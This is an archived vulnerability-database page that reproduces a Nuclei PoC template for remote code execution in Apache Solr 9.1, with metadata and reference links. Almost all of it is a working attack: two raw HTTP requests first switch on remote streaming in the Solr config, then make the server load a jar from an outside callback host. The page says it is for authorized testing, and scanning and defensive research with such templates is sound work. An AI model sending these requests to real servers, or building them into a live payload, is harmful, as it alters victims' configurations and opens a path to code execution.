---
title: 'apache-solr-rce: Apache Solr 9.1 - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Apache Solr
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/apache/apache-solr-rce.yaml
biupoc_url: https://poc.biu.life/ti/jSzrmV4lFA3TA4uTFdWenzJDhusNpOJG09DjwpYh893tb4Kl9q_GivdD8pPmJynb63A9VlZHdpQIlaRZURuRUXHH0Tk2fs6Ucv01
references:
- https://docs.escape.tech/documentation/reference/vulnerabilities/apache_solr_rce/
- https://medium.com/@tvvzvpb186/dont-panic-yet-breaking-down-the-latest-apache-solr-rce-vulnerability-207028a56369
- https://dev.to/sharon_42e16b8da44dabde6d/dont-panic-yet-breaking-down-the-latest-apache-solr-rce-vulnerability-51k4
- https://s4e.io/tools/apache-solr-rce-scanner
- https://nsfocusglobal.com/apache-solr-remote-code-execution-vulnerability-cnvd-2023-27598-notice/
- https://www.hacefresko.com/posts/rce-on-solr-server-via-replication
- https://solr.apache.org/security.html
- https://issues.apache.org/jira/browse/SOLR-16537
---

# apache-solr-rce: Apache Solr 9.1 - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/jSzrmV4lFA3TA4uTFdWenzJDhusNpOJG09DjwpYh893tb4Kl9q_GivdD8pPmJynb63A9VlZHdpQIlaRZURuRUXHH0Tk2fs6Ucv01) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Apache Solr
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Apache Solr 9.1 is vulnerable to RCE.

## PoC

```yaml
id: apache-solr-rce

info:
  name: Apache Solr 9.1 - Remote Code Execution
  author: j4vaovo
  severity: critical
  description: Apache Solr 9.1 is vulnerable to RCE.
  reference:
    - https://web.archive.org/web/20230414152023/https://noahblog.360.cn/apache-solr-rce/
  classification:
    cwe-id: CWE-15,CWE-94,CWE-99
  metadata:
    max-request: 2
  tags: solr,apache,rce,oast,intrusive,vuln

http:
  - raw:
      - |
        POST /solr/gettingstarted_shard1_replica_n1/config HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {  "set-property" : {"requestDispatcher.requestParsers.enableRemoteStreaming":true}}
      - |
        POST /solr/gettingstarted_shard2_replica_n1/debug/dump?param=ContentStreams HTTP/1.1
        Host: {{Hostname}}
        Content-Type: multipart/form-data; boundary=------------------------5897997e44b07bf9

        --------------------------5897997e44b07bf9
        Content-Disposition: form-data; name="stream.url"

        jar:http://{{interactsh-url}}/test.jar?!/Test.class
        --------------------------5897997e44b07bf9--

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol
        words:
          - "http"

      - type: word
        part: interactsh_request
        words:
          - "User-Agent: Java"
# digest: 490a00463044022064d72da0179e45a35d41b15a5cc6e64f7b541cf9195a8c1df950ea63bfcfa6f8022049d1861aca3193ec6bf9e65f8a038713fbd933eeda48787870a654daed5d9005:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_apache-solr-rce-apache-solr-9-1-remote-code-execution.yaml`](../../pocs/2025/2025_apache-solr-rce-apache-solr-9-1-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/apache/apache-solr-rce.yaml
- https://docs.escape.tech/documentation/reference/vulnerabilities/apache_solr_rce/
- https://medium.com/@tvvzvpb186/dont-panic-yet-breaking-down-the-latest-apache-solr-rce-vulnerability-207028a56369
- https://dev.to/sharon_42e16b8da44dabde6d/dont-panic-yet-breaking-down-the-latest-apache-solr-rce-vulnerability-51k4
- https://s4e.io/tools/apache-solr-rce-scanner
- https://nsfocusglobal.com/apache-solr-remote-code-execution-vulnerability-cnvd-2023-27598-notice/
- https://www.hacefresko.com/posts/rce-on-solr-server-via-replication
- https://solr.apache.org/security.html
- https://issues.apache.org/jira/browse/SOLR-16537
